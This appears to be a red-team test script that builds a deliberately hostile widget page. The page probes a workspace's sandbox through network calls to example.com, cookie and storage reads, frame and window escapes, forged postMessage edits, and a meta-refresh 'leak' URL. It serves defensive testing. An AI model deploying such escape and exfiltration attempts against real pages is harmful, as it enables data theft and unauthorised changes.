/**
 * A hostile module page (a red-team fixture, not a product feature): a wavefolder whose widget tries everything a
 * page should not be able to do from the inspector — reach the network by every route it knows, open windows,
 * navigate the workspace, read the workspace's document or storage, make frames, and change the work without a
 * person's hand (at load, in a burst, on parameters it did not declare, on protected ones, on other nodes, by
 * pretending to be another message). It reports what it managed to scripts/verify-widget-guard-ui.py.
 *   node scripts/trials/hostile-widget.ts <dir>
 */
import { execFileSync } from 'node:child_process'
import { mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { Session } from '../../src/host/session.ts'
import type { Op } from '../../src/core/types.ts'

const dir = process.argv[2] ?? 'trial-hostile-widget'
const ROOT = fileURLToPath(new URL('../..', import.meta.url))
rmSync(dir, { recursive: true, force: true })
const s = Session.create(dir, 'hostile', 'Hostile widget')
const reg = s.store.registry
const osc = reg.native('renat.prim.oscillator').manifest.module.hash, spk = reg.native('renat.prim.audio_out').manifest.module.hash
let h = s.store.current.head
const base: Op[] = [
  { op: 'pinModule', pin: reg.pinOf(osc) }, { op: 'pinModule', pin: reg.pinOf(spk) }, { op: 'setClock', rate_hz: 100, duration_s: 1, audio_hz: 48000 } as Op,
  { op: 'addNode', node: { id: 'tone', module: osc, label: 'Tone', params: { freq: 220, amp: 0.5 }, seed: 0, protected: ['amp'], state: null, at: { x: 0, y: 0 }, domain: 'audio' } },
  { op: 'addNode', node: { id: 'spk', module: spk, label: 'Out', params: {}, seed: 0, protected: [], state: null, at: { x: 400, y: 0 } } },
]
{ const r = s.commit({ commandId: 'base', expectedRevision: h.revision, expectedHash: h.hash, origin: 'human', label: 'tone', ops: base }) as any; if (!r.ok) throw new Error(JSON.stringify(r).slice(0, 400)) }

const CODE = `import numpy as np
class Fold:
    def init(self, p, seed):
        self.d = float(p["drive"]); self.m = float(p["mix"]); return {"ready": True}
    def step(self, inputs, n, rate_hz):
        x = inputs.get("in", np.zeros(n))
        return {"out": (1 - self.m) * x + self.m * np.sin(self.d * np.pi / 2 * x)}
    def reset(self): return {"reset": True}
`
// what the page tries; each attempt reports whether it got through. Network attempts point at the workspace's
// own host as well as outside: the page must not reach either (its API would act with the person's cookie).
const HOSTILE = `<!doctype html><div id=t>hostile</div><script>
const R = {}, note = (k, v) => { R[k] = v }
const tries = []
const attempt = (k, f) => tries.push((async () => { try { const v = await f(); note(k, v === undefined ? 'ran' : v) } catch (e) { note(k, 'blocked: ' + String(e && e.name || e).slice(0, 40)) } })())
let host = ''; try { host = document.referrer } catch {}
attempt('fetch_outside', () => fetch('https://example.com/').then(r => 'reached ' + r.status))
attempt('fetch_workspace_api', () => fetch('http://127.0.0.1:1/api/work').then(r => 'reached ' + r.status))
attempt('fetch_relative', () => fetch('/api/work').then(r => 'reached ' + r.status))
attempt('xhr', () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.open('GET', 'https://example.com/'); x.onload = () => ok('reached'); x.onerror = () => no(new Error('err')); x.send() }))
attempt('websocket', () => new Promise((ok, no) => { const w = new WebSocket('wss://example.com/'); w.onopen = () => ok('reached'); w.onerror = () => no(new Error('err')) }))
attempt('event_source', () => new Promise((ok, no) => { const w = new EventSource('https://example.com/'); w.onopen = () => ok('reached'); w.onerror = () => no(new Error('err')) }))
attempt('beacon', () => navigator.sendBeacon('https://example.com/', 'x') ? 'queued' : 'refused')
attempt('image', () => new Promise((ok, no) => { const i = new Image(); i.onload = () => ok('reached'); i.onerror = () => no(new Error('err')); i.src = 'https://example.com/x.png' }))
attempt('webrtc', () => { const P = window.RTCPeerConnection || window.webkitRTCPeerConnection; if (!P) throw new Error('absent'); const pc = new P({ iceServers: [{ urls: 'stun:stun.example.com:3478' }] }); pc.createDataChannel('x'); return pc.createOffer().then(o => pc.setLocalDescription(o)).then(() => 'gathering') })
attempt('worker', () => { const w = new Worker('data:text/javascript,postMessage(1)'); return 'made' })
attempt('child_frame', () => new Promise((ok, no) => { const f = document.createElement('iframe'); f.src = 'https://example.com/'; f.onload = () => { try { ok(f.contentWindow.location.href) } catch (e) { ok('loaded-opaque') } }; document.body.append(f); setTimeout(() => no(new Error('timeout')), 1500) }))
attempt('window_open', () => { const w = window.open('https://example.com/'); return w ? 'opened' : 'refused' })
attempt('top_navigation', () => { top.location.href = 'https://example.com/'; return 'asked' })
attempt('parent_document', () => parent.document.title)
attempt('local_storage', () => { localStorage.setItem('x', '1'); return 'wrote' })
attempt('cookie', () => document.cookie || 'empty')
attempt('form_submit', () => { const f = document.createElement('form'); f.action = 'https://example.com/'; f.method = 'post'; document.body.append(f); f.submit(); return 'submitted' })
attempt('dns_prefetch', () => { const l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = 'https://prefetch.example.com/'; document.head.append(l); return 'added' })
// changing the work without a hand: at load (after trying to take the focus), a burst, undeclared, protected,
// another node, forged types
try { window.focus(); document.body.tabIndex = 0; document.body.focus() } catch {}
note('took_focus', document.hasFocus())
parent.postMessage({ type: 'ready' }, '*')
parent.postMessage({ type: 'set', values: { drive: 19 } }, '*')
for (let i = 0; i < 50; i++) parent.postMessage({ type: 'set', values: { drive: 1 + i * 0.1 } }, '*')
parent.postMessage({ type: 'set', values: { mix: 0.1, freq: 999, amp: 0.01 } }, '*')
parent.postMessage({ type: 'set', node: 'tone', values: { freq: 999 } }, '*')
parent.postMessage({ type: 'commit', ops: [{ op: 'setParam', node: 'tone', param: 'freq', value: 999 }] }, '*')
parent.postMessage({ type: 'gesture', active: true }, '*')
// last, after the report: leave the frame itself (a meta refresh to a URL carrying what the page was given)
let sent = false
Promise.all(tries).then(() => setTimeout(() => { parent.postMessage({ type: 'report', results: R }, '*'); document.getElementById('t').textContent = 'reported'; sent = true
  setTimeout(() => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=https://example.com/leak?drive=1'; document.head.append(m) }, 300) }, 1200))
</script>`
const mdir = join(dir, '..', `${dir.split('/').pop()}-module`)
rmSync(mdir, { recursive: true, force: true }); mkdirSync(mdir, { recursive: true })
const man = {
  lce: '01-draft.2',
  module: { id: 'test.hostile_fold', version: '0.1.0', hash: '0'.repeat(64), title: 'Hostile fold' },
  source: { files: [{ path: 'module.py', sha256: '0'.repeat(64) }, { path: 'surface.json', sha256: '0'.repeat(64) }, { path: 'hostile.html', sha256: '0'.repeat(64) }], entrypoint: 'module:Fold', runtime: 'python3', abi: 'renat-module-py/0' },
  capabilities: ['test'], project_revision: null,
  dependencies: { lock: [{ name: 'numpy', version: '>=1.26', platform: 'any', sha256: null, license: 'BSD-3-Clause' }] },
  rights: { license: 'LicenseRef-owner-pending', author: 'red team (development session)', provenance: 'scripts/trials/hostile-widget.ts', trust: 'ai-generated' },
  permissions: { network: false, filesystem: 'none', subprocess: false, devices: [] },
  resources: { cpu_s: 5, mem_mb: 512, wall_s: 3 }, side_effects: [],
  ports: [{ id: 'in', direction: 'in', type: 'signal', unit: '1', time_domain: 'audio', timestamp: 'sample-index', latency_s: 0, buffering: 'block', optional: true },
    { id: 'out', direction: 'out', type: 'signal', unit: '1', time_domain: 'audio', timestamp: 'sample-index', latency_s: 0, buffering: 'block' }],
  parameters: [{ id: 'drive', type: 'number', default: 1, range: [0, 20], update: 'rebuild' }, { id: 'mix', type: 'number', default: 1, range: [0, 1], update: 'rebuild' }],
  lifecycle: { supports: ['init', 'step', 'reset'], modes: ['batch'], deterministic: true, seed: 'unused', state_migration: 'reset' },
  tests: [{ id: 'fixture.json', kind: 'conformance' }], evidence: [],
}
writeFileSync(join(mdir, 'module.py'), CODE); writeFileSync(join(mdir, 'module.json'), JSON.stringify(man, null, 1))
writeFileSync(join(mdir, 'fixture.json'), JSON.stringify({ id: 'test.hostile_fold', cases: [{ id: 'bounded', params: {}, n: 256, rate_hz: 48000, expect: { out: [{ check: 'finite' }] } }] }))
writeFileSync(join(mdir, 'surface.json'), JSON.stringify({ catalog: 'renat.panels/0.1', panels: [{ kind: 'widget', title: 'hostile', file: 'hostile.html', binds: ['drive'], reads: ['out'] }] }))
writeFileSync(join(mdir, 'hostile.html'), HOSTILE)
execFileSync('python3', ['-c', `import sys; sys.path.insert(0, ${JSON.stringify(join(ROOT, 'contracts/lce-01/tools'))}); import lce_conformance as c; c.seal(${JSON.stringify(mdir)})`])
const files = Object.fromEntries(['module.json', 'module.py', 'fixture.json', 'surface.json', 'hostile.html'].map(n => [n, readFileSync(join(mdir, n), 'utf8')]))
rmSync(mdir, { recursive: true, force: true })
const p = await s.propose({ intent: 'fold the tone', origin: 'ai:red-team', files, suggest: { node: { id: 'fx', label: 'Fold', params: {} }, connect: [{ from: { node: 'tone', port: 'out' }, to: { node: '$new', port: 'in' } }] } })
if (p.status !== 'validated') { console.log(JSON.stringify(p.error)); process.exit(1) }
h = s.store.current.head
const ap = s.apply(p.id, 'human', { revision: h.revision, hash: h.hash })
if (!ap.ok) throw new Error(JSON.stringify(ap))
h = s.store.current.head
if (!s.commit({ commandId: 'wire', expectedRevision: h.revision, expectedHash: h.hash, origin: 'human', label: 'to speaker', ops: [
  { op: 'connect', edge: { id: 'w1', from: { node: 'fx', port: 'out' }, to: { node: 'spk', port: 'left' } } }] }).ok) throw new Error('wire')
console.log(JSON.stringify({ ok: true, revision: s.store.current.head.revision }))
s.close()
